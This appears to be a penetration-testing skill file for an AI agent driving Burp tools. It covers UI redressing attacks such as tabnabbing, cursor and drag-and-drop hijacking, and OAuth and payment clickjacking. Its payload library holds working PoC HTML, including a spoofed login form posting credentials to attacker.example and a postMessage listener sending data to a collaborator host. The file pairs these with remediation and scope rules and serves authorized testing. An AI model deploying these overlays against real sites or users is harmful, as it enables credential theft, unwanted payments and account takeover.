---
skill: ui-redressing
name: UI Redressing Testing
version: 1.0.0
category: client-side
severity: medium-high
owasp: [A05:2021]
cwe: [CWE-1021, CWE-346]
tags: [vapt, ui-redress, clickjacking, tabnabbing, overlay]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap]
inputs: [target, endpoints, sensitive_actions]
outputs: [findings.json, poc/, evidence/]
---

# UI Redressing

## Purpose
Detect UI redressing attacks beyond classic clickjacking — tabnabbing,
drag-and-drop hijacking, cursor hijacking, iframe overlay, content
spoofing, and multi-window attacks that trick users into unintended
actions or data disclosure.

## When to Use
- Any app where user interaction can be coerced.
- Pages with sensitive actions (login, transfer, delete, share).
- Pages that load untrusted external content.
- Pages with `target="_blank"` links (tabnabbing).
- Any page allowing framing, drag-and-drop, or iframe overlay.
- Password fields, payment fields, and forms.

## Preconditions & Signals
- No `X-Frame-Options` / `CSP frame-ancestors`.
- `target="_blank"` without `rel="noopener noreferrer"`.
- Window opened without `noopener`.
- Passwords auto-fillable in iframes.
- Shared DOM between pages (SPA).
- Drag-and-drop on sensitive fields.
- Cursor visible over iframes.

## Agent Workflow
1. **Enumerate sensitive actions and pages** via `get_sitemap` and
   `get_proxy_history`.
2. **Test clickjacking surface** (see `44-clickjacking`).
3. **Test tabnabbing**:
   - Find links with `target="_blank"`.
   - Check `rel` attribute for `noopener` / `noreferrer`.
   - If missing, craft a page that opens target in a new tab and then
     redirects the original tab to a phishing page.
4. **Test drag-and-drop hijacking**:
   - Identify fields that accept drag-and-drop (search boxes, upload
     areas, text inputs).
   - Craft a page that tricks the user into dragging text into a
     hidden iframe field.
5. **Test cursor hijacking**:
   - Position a fake cursor over an iframe button.
   - Trick the user into clicking what looks like an empty area.
6. **Test form autofill hijacking**:
   - Can an attacker iframe a login form and use browser autofill to
     capture credentials?
   - Test with a password manager / browser autofill.
7. **Test content spoofing**:
   - Does the app reflect user content into a page with weak
     sanitization (HTML injection, see `16-html-injection`)?
   - Can an attacker craft a page that looks like the target app?
8. **Test multi-window attacks**:
   - Popup + opener manipulation (`window.opener`).
   - `window.name` persistence.
   - Cross-window messaging (`postMessage`) abuse.
9. **Test OAuth consent clickjacking**:
   - Can the OAuth consent screen be framed?
   - Can a hidden iframe grant OAuth permissions?
10. **Test payment form clickjacking**:
    - Can the payment page be framed?
    - Can attacker change the amount via hidden field?
11. **Confirm** — demonstrate unintended action or data leak.
12. **Evidence** — PoC HTML, browser screenshot, network trace.

## Payload Library

**Tabnabbing — noopener bypass**
```html
<a href="https://target.example" target="_blank">Open in new tab</a>
<!-- If target has no rel="noopener", the new tab's window.opener
     points back to attacker. Attacker can then redirect the original
     tab. -->
<script>
  // In the target page (if attacker can execute JS — XSS),
  // window.opener.location = 'https://phishing.example';
</script>
```

**Tabnabbing — opener attack**
```html
<a href="https://target.example" target="_blank" rel="noopener">safe</a>
<a href="https://target.example" target="_blank" rel="noreferrer">safe</a>
<a href="https://target.example" target="_blank">vulnerable</a>
```

**Tabnabbing — reverse tabnabbing**
```html
<!-- Target page has:
     <a href="https://attacker.example" target="_blank">
     Attacker page has:
     if (window.opener) window.opener.location = 'https://phishing.example';
-->
```

**Drag-and-drop hijacking**
```html
<style>
  iframe {
    position: fixed;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    opacity: 0.0001;
    z-index: 9999;
  }
  .draggable {
    position: fixed;
    top: 100px;
    left: 100px;
    padding: 10px;
    background: #ccc;
    cursor: move;
    z-index: 10000;
  }
</style>
<div class="draggable" draggable="true"
     ondragstart="event.dataTransfer.setData('text/plain','ATTACKER PAYLOAD')">
  Drag me
</div>
<iframe src="https://target.example/transfer?to=attacker"></iframe>
<!-- User drags the text, drops it into the hidden iframe's
     amount field or similar. -->
```

**Cursor hijacking**
```html
<style>
  body { cursor: none; }
  iframe {
    position: fixed; top: 0; left: 0; width: 100%; height: 100%;
    opacity: 0.0001; z-index: 1;
  }
  .fake-cursor {
    position: fixed; width: 16px; height: 16px;
    background: url('cursor.png') no-repeat;
    z-index: 100;
    pointer-events: none;
  }
</style>
<div class="fake-cursor" id="cursor"></div>
<script>
  document.addEventListener('mousemove', e => {
    document.getElementById('cursor').style.left = e.clientX + 'px';
    document.getElementById('cursor').style.top = e.clientY + 'px';
  });
</script>
<iframe src="https://target.example/account/delete"></iframe>
<!-- User thinks they're clicking empty space or their own UI,
     actually clicking the target's delete button. -->
```

**Form autofill hijacking**
```html
<iframe src="https://target.example/login" name="login"></iframe>
<script>
  // Browser autofills the form with saved credentials.
  // Attacker reads values via:
  login.document.forms[0].elements[0].value  // same-origin only!
  // Cross-origin: no direct access, but attacker can still trigger
  // the form submission via clickjacking.
</script>
```

**Content spoofing via HTML injection (chain)**
```html
<!-- If target has HTML injection, attacker can inject a spoofed
     login form that posts credentials to attacker's server. -->
<form action="https://attacker.example/steal" method="POST">
  <input name="username" placeholder="Username">
  <input name="password" type="password" placeholder="Password">
  <button>Sign in</button>
</form>
```

**OAuth consent clickjacking**
```html
<style>iframe{opacity:0.0001;position:fixed;top:0;left:0;width:100%;height:100%}</style>
<iframe src="https://idp.example/oauth/authorize?client_id=TARGET&scope=email+offline_access&redirect_uri=https://attacker.example/cb"></iframe>
<!-- User thinks they clicked a page, actually grants OAuth to attacker. -->
```

**Payment form clickjacking**
```html
<iframe src="https://target.example/checkout" style="opacity:0.0001;position:fixed;top:0;left:0;width:100%;height:100%"></iframe>
<!-- Attacker overlays their own "Confirm" button; user clicks,
     target's checkout processes. -->
```

**Window.name persistence**
```html
<script>
window.name = 'stolen';
location = 'https://target.example/';
</script>
<!-- In target page, if any script reads window.name, data flows. -->
```

**postMessage hijacking**
```html
<script>
// Attacker hosts this on evil.example
window.addEventListener('message', e => {
  if (e.origin === 'https://target.example') {
    fetch('https://COLLAB/?m=' + btoa(JSON.stringify(e.data)));
  }
});
</script>
<iframe src="https://target.example/embed"></iframe>
<!-- If target's embed page postMessages data to parent without
     origin checking, attacker receives it. -->
```

**Multi-window attack (popup + opener)**
```html
<script>
const w = window.open('https://target.example/settings', 'popup');
// Attacker can navigate the popup, listen to events, etc.
</script>
```

**Reverse tabnabbing via window.open**
```javascript
const w = window.open('https://target.example/settings');
// If target has links that use `target="_blank"` without noopener,
// and user clicks them, attacker can redirect the original tab.
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Frameable page + sensitive action | UI redressing vulnerable |
| `target="_blank"` without `rel="noopener"` | Tabnabbing risk |
| iframe overlay works | Clickjacking confirmed |
| Drag-and-drop into hidden iframe | Drag-and-drop hijack confirmed |
| Cursor hijack works | Cursor hijack confirmed |
| OAuth consent frameable | OAuth consent abuse |
| Payment page frameable | Payment abuse |
| postMessage origin not checked | Cross-origin data leak |

## False Positives
- Page has `X-Frame-Options: DENY` / `CSP frame-ancestors 'none'`.
- `target="_blank"` has `rel="noopener noreferrer"`.
- Sensitive action requires re-auth / MFA / typed confirmation.
- OAuth consent screen has `X-Frame-Options: DENY`.
- Page has no state-changing actions.
- Drag-and-drop into field is rejected by the app.

## Burp MCP Hooks
- `get_sitemap` + `get_proxy_history` to enumerate sensitive pages.
- `send_http1_request` to inspect headers of each page.
- `set_active_editor_contents` for capturing response headers.
- `send_burp_collaborator` for OOB if the redressed action triggers
  a notification/email (e.g., account change alert).

## Reporting
Page, attack type (tabnabbing/drag-and-drop/cursor hijack/overlay),
payload, PoC HTML, screenshot, sensitive action exposed, impact
(account takeover, data disclosure, payment abuse), CVSS.

## Remediation
- `CSP frame-ancestors 'none'` + `X-Frame-Options: DENY` on all pages
  with sensitive actions.
- `rel="noopener noreferrer"` on all `target="_blank"` links.
- `window.open()` with `noopener` (in window features).
- For OAuth: use `state` parameter + PKCE + CSP `frame-ancestors
  'none'` on consent screen.
- For payment: require user gesture, 3DS, re-auth.
- For forms: validate origin on POST; use CSRF token.
- For postMessage: validate `event.origin` strictly.
- For drag-and-drop: reject untrusted content types; validate on
  server.
- Consider user education for phishing / redressing attacks.

## Safety & Rules
- Authorized scope only.
- Do not host PoC on target domain.
- Use test accounts; do not trick real users.
- Do not abuse OAuth consent for real applications.
- Do not exfiltrate real data via overlay — use canary tokens.
- Clean up test artifacts.
- Log every request.

## References
- OWASP: "Clickjacking" + "UI Redressing"
- CWE-1021 / CWE-346
- "UI Redressing" research by Michal Zalewski
- PortSwigger: "Clickjacking" and "Tabnabbing"
- "Cursorjacking" research